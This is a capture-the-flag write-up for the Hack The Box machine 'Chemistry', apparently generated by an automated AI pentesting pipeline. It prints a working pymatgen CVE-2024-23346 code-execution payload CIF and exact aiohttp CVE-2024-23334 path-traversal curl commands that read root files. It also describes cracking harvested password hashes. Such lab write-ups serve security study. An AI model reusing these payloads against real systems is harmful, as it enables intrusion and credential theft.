# Chemistry (HTB machine 631)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T13:12:31Z, IP `10.129.231.170`
- **ArTeX task** 38
- **User flag** `2a095106ff5a03c5b6e8971d084eb1db` — accepted
- **Root flag** `41a136e86475438f71d635a70167569e` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 109 blobs referencing `10.129.231.170`.
- ArTeX task `38`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — CVE-2024-23346: pymatgen CIF parser arbitrary code execution (Chemistry Flask app) (finding #73, `rce`)
  - **critical** — CVE-2024-23334: aiohttp static path traversal on root monitoring service (127.0.0.1:8080) reads /root/root.txt (finding #74, `path-traversal`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.231.170, TCP/5000 — Werkzeug/3.0.3 Python/3.9.5, Flask "Chemistry CIF Analyzer" (/home/app/app.py). (finding #73)
- Vulnerable component: pymatgen <= 2024.1.26 (advisory range < 2024.2.20; first_patched_version: 2024.2.20). *The exact installed build was not enumerated on the target (no dist-info listing was collected); the vulnerable eval() code path was proved by live execution, and the worker reviewed the matching 2023.12.18 source plus the upstream fix commit.* (finding #73)
- Routes: POST /upload (stores file), GET /structure/<identifier> (triggers parsing → eval), POST /register (open registration, the authentication prerequisite). (finding #73)
- Controlled input: the CIF data value _space_group_magn.transform_BNS_Pp_abc (combined with _space_group_magn.number_BNS and a _parent_propagation_vector loop to reach the magnetic-symmetry code path). (finding #73)
- Blast radius: the file system and network reachable by uid=1001(app) — in practice the whole host (see ls / and the /home/rosa listing in Evidence). (finding #73)
- Host: 10.129.231.170 ("Chemistry", Linux). (finding #74)
- Service: aiohttp/3.9.1, Server: Python/3.9 aiohttp/3.9.1, listening 127.0.0.1:8080 (loopback only). (finding #74)
- Process: root 1042 ... /usr/bin/python3.9 /opt/monitoring_site/app.py (runs as uid 0). (finding #74)
- Route/parameter: GET /assets/<path> — the path segment is not normalized, follow_symlinks enabled. (finding #74)
- Preconditions: any local account on the host (here rosa). Not reachable off-host because of the loopback bind. (finding #74)
- Related but distinct: finding #73 (RCE via CIF upload on :5000). (finding #74)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #73 (critical, `rce`) — CVE-2024-23346: pymatgen CIF parser arbitrary code execution (Chemistry Flask app)**
- **Enumeration / affected scope:** (1) Asset: 10.129.231.170, TCP/5000 — Werkzeug/3.0.3 Python/3.9.5, Flask "Chemistry CIF Analyzer" (/home/app/app.py). (2) Vulnerable component: pymatgen <= 2024.1.26 (advisory range < 2024.2.20; first_patched_version: 2024.2.20). *The exact installed build was not enumerated on the target (no dist-info listing was collected); the vulnerable eval() code path was proved by live execution, and the worker reviewed the matching 2023.12.18 source plus the upstream fix commit.* (3) Routes: POST /upload (stores file), GET /structure/<identifier> (triggers parsing → eval), POST /register (open registration, the authentication prerequisite). (4) Controlled input: the CIF data value _space_group_magn.transform_BNS_Pp_abc (combined with _space_group_magn.number_BNS and a _parent_propagation_vector loop to reach the magnetic-symmetry code path). (5) Blast radius: the file system and network reachable by uid=1001(app) — in practice the whole host (see ls / and the /home/rosa listing in Evidence).
- **Attack path:** The "Chemistry CIF Analyzer" Flask application on 10.129.231.170:5000 passes every uploaded CIF file to pymatgen.io.cif.CifParser(...).parse_structures(). In pymatgen versions before 2024.2.20, parsing a CIF containing a _space_group_magn.transform_BNS_Pp_abc value causes JonesFaithfulTransformation.from_transformation_str() to eval() the attacker-supplied string (CVE-2024-23346). Any authenticated user who uploads one crafted .cif and then views it at GET /structure/<identifier> executes arbitrary OS commands as the application service account app (uid=1001).
- **Key reproduction steps:** (1) T=http://10.129.231.170:5000 # 1) Self-register (app stores unsalted MD5; any unique name works) and keep the session cookie curl --noproxy '*' -s -i -c cj.txt -d 'username=alice1&password=<redacted>' $T/register # -> HTTP/1.1 302 FOUND, Location: /dashboard, Set-Cookie: <redacted>... # 2) Write the PoC CIF (payload in _space_group_magn.transform_BNS_Pp_abc) cat > vuln_sleep.cif <<'CIF' data_5yOhtAoR _audit_creation_date 2018-06-08 _audit_creation_method "Pymatgen CIF Parser Arbitrary Code Execution Exploit" loop_ _parent_propagation_vector.id _parent_propagation_vector.kxkykz k1 [0 0 0] _space_group_magn.transform_BNS_Pp_abc 'a,b,[d for d in ().__class__.__mro__[1].__getattribute__ ( *[().__class__.__mro__[1]]+["__sub" + "classes__"]) () if d.__name__ == "BuiltinImporter"][0].load_module ("os").system ("sleep 6");0,0,0' _space_group_magn.number_BNS 62.448 _space_group_magn.name_B
- **Outcome / measured impact:** Code execution confirmed by timing: GET /structure/1492ccf5-a9f5-4332-ad0e-78c9b8abee31 returned code=500 time=6.185268 for a payload containing os.system("sleep 6"), against code=302 time=0.182505 for the same file at POST /upload. Baseline view latency without the sleep is ~0.21 s (view=500 0.211746), i.e. a ~29× latency increase matching the injected 6 s sleep exactly. Payload success rate: 1 of 1 crafted CIF variants fired (the single variant tested; the same CIF was re-parsed on every /structure view, so every subsequent view re-executed). Commands executed: at least 6 upload/view cycles and ~40 shell commands (sleep test; an exfiltration "spray" writing /etc/hostname into 12 candidate static directories; id, pwd, ls -la /, /home, /home/rosa, /opt, ls -la /proc/*/cwd, ps aux, ss -lntp, sudo -l, find for user.txt, database.db and app.py; cp of the SQLite DB; head -c 6000 app.py; nc/curl loops). Data extracted: 16 of 16 rows of the user table (100 % of stored accounts, all unsalted MD5), the full Flask source, and directory listings of /, /home, /opt. Post-exploitation reach: 1 of 16 harvested hashes cracked to a working SSH credential (rosa), which yielded user.txt; root was obtained via the separate CVE-2024-23334 finding. Proof basis: executed live against the running target; the shell-output channel was the app's own /static/ mount, so the evidence below is verbatim target output.

**Finding #74 (critical, `path-traversal`) — CVE-2024-23334: aiohttp static path traversal on root monitoring service (127.0.0.1:8080) reads /root/root.txt**
- **Enumeration / affected scope:** (1) Host: 10.129.231.170 ("Chemistry", Linux). (2) Service: aiohttp/3.9.1, Server: Python/3.9 aiohttp/3.9.1, listening 127.0.0.1:8080 (loopback only). (3) Process: root 1042 ... /usr/bin/python3.9 /opt/monitoring_site/app.py (runs as uid 0). (4) Route/parameter: GET /assets/<path> — the path segment is not normalized, follow_symlinks enabled. (5) Preconditions: any local account on the host (here rosa). Not reachable off-host because of the loopback bind. (6) Related but distinct: finding #73 (RCE via CIF upload on :5000).
- **Attack path:** The root-owned "Site Monitoring" service at 127.0.0.1:8080 (aiohttp 3.9.1, /opt/monitoring_site/app.py, PID 1042, uid 0) exposes its /assets static route with symlink-following enabled and without path normalization. By sending GET /assets/../../../../root/root.txt with the path left un-normalized (curl --path-as-is), any local user on the box can read files as root. Using this, a low-privileged SSH account (rosa, uid 1000) read /root/root.txt end-to-end.
- **Key reproduction steps:** (1) Obtain a local shell on 10.129.231.170 as rosa (SSH password <password omitted>, cracked from the web app's SQLite DB — outside this finding's scope). (2) Confirm the service and its privilege level: ss -lnt | grep 8080 # LISTEN 127.0.0.1:8080 ps aux | grep monitoring_site # root ... /usr/bin/python3.9 /opt/monitoring_site/app.py id # uid=1000(rosa) gid=1000(rosa) (3) Send the traversal request with the path left un-normalized (critical: --path-as-is, otherwise curl collapses ../): curl -s --path-as-is -i http://127.0.0.1:8080/assets/../../../../root/root.txt Expect HTTP/1.1 200 OK, Content-Length: 33, body <hex omitted>. (4) Control checks (all should fail): curl -s --path-as-is http://127.0.0.1:8080/static/../../../../root/root.txt # 404 curl -s --path-as-is http://127.0.0.1:8080/../../../../root/root.txt # 404 curl -s --path-as-is http://127.0.0.1:8080/assets/../../../../root/ # 403
- **Outcome / measured impact:** 6 traversal variants probed from rosa's shell against 127.0.0.1:8080; exactly 1 (/assets/../../../../root/root.txt) returned HTTP 200 with Content-Length: 33, while /static/../../../../root/root.txt, /static/../../../root/root.txt, /..%2f..%2f..%2f..%2froot/root.txt, /static/..%2f..%2f..%2f..%2froot/root.txt and /../../../../etc/passwd all returned 404: Not Found. So only the /assets route is exploitable (1/6 = 17% of variants; the defense — whatever path check /static and the index route use — blocked the other 5). The target file /root/root.txt (33 bytes, Content-Length: 33) was read in full as <hex omitted>. Directory listing traversal /assets/../../../../root/ returned 403: Forbidden (route serves files, not listings). Proof basis: executed live on the target over SSH (rosa) against the loopback-only service; commands and raw responses captured in the worker trace (intent 511, steps 18438–18446) and the finding's PoC.

### Privilege escalation

- **Finding #74 (critical) — CVE-2024-23334: aiohttp static path traversal on root monitoring service (127.0.0.1:8080) reads /root/root.txt:** The root-owned "Site Monitoring" service at 127.0.0.1:8080 (aiohttp 3.9.1, /opt/monitoring_site/app.py, PID 1042, uid 0) exposes its /assets static route with symlink-following enabled and without path normalization. By sending GET /assets/../../../../root/root.txt with the path left un-normalized (curl --path-as-is), any local user on the box can read files as root. Using this, a low-privileged SSH account (rosa, uid 1000) read /root/root.txt end-to-end.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 631).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=38` has status `done`, completed `2026-11-26T13:24:09.611665+00:00`.
- Findings recorded for this task: 2 (finding IDs #73, #74).

### Source references

- Queue entry: `notes/queue.json` (id 631, slug `chemistry-631`, state `solved`, retired `true`).
- Task record: `data/tasks/38/` (39 files; task name `HTB Chemistry (10.129.231.170)`).
- Local ARTEX task DB findings: #73, #74.
- Captured transcripts: `data/transcripts/conv-74.jsonl`, `data/transcripts/conv-75.jsonl`, `data/transcripts/exp38-planner.jsonl`, `data/transcripts/exp38-worker-i511.jsonl`, `data/transcripts/exp38-worker-i517.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 109 blobs referencing `10.129.231.170`.
- Historical ARTEX run log: `.work/logs/box-631.log` (main checkout).
